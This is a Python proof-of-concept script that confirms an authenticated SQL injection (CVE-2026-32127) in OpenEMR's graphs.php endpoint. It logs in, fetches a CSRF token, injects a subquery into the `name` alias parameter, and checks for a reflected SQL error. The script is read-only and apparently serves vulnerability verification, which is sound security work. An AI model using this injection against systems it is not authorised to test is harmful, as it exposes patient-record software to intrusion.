#!/usr/bin/env python3
"""
CVE-2026-32127 - OpenEMR < 8.0.0.1 Authenticated SQL Injection in graphs.php (read/confirm only)

library/ajax/graphs.php builds a SELECT where the POST param `name` is concatenated into
the column-ALIAS position via add_escape_custom() (escapes quotes but NOT commas/parens/
subqueries). With table starting 'LBF' the vulnerable LBF branch runs:
    SELECT ld.field_value AS <name>, IF(...) AS date FROM forms ...
An authenticated user (patients/med ACL) can inject SQL via `name`. Endpoint is CSRF-gated
(csrf_token_form), so a valid session token is fetched and supplied first.

Confirm (error-based, read-only): inject a reference to a non-existent table inside a
subquery in the alias; the server echoes a SQL preparation error that REFLECTS our injected
marker, while a benign name does not. No data is written, deleted, or exfiltrated.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/library/ajax/graphs.php"
MARKER = "amndr_no_such_tbl_x7"


def attempt(sess, base, site, name_val):
    tok = get_csrf(sess, base, site)  # session-wide default token
    if not tok:
        return None
    try:
        r = sess.post(base + ENDPOINT, params={"site": site},
                      data={"csrf_token_form": tok, "table": "LBFamndr",
                            "name": name_val, "title": "t"},
                      timeout=20, verify=False)
        return r.text
    except requests.RequestException:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    benign = attempt(sess, base, args.site, "xx")
    injected = attempt(sess, base, args.site, "xx, (SELECT 1 FROM %s) zz" % MARKER)
    if benign is None or injected is None:
        print("[-] No CSRF token / request failed (endpoint may be CSRF-gated and token missing).")
        return 2

    inj_err = ("sql statement failed" in injected.lower() or "query failed" in injected.lower()) \
        and MARKER in injected
    ben_err = ("sql statement failed" in benign.lower() or "query failed" in benign.lower())

    if inj_err and not ben_err:
        print("[+] CVE-2026-32127 CONFIRMED - alias-position SQL injection in graphs.php `name`.")
        print("[+] Injected marker reflected in SQL error:")
        idx = injected.lower().find("sql statement failed")
        print(injected[idx:idx + 300])
        return 0
    print("[-] Not confirmed (no differential SQL error). injected_head=%r" % injected[:160])
    return 2


if __name__ == "__main__":
    sys.exit(main())
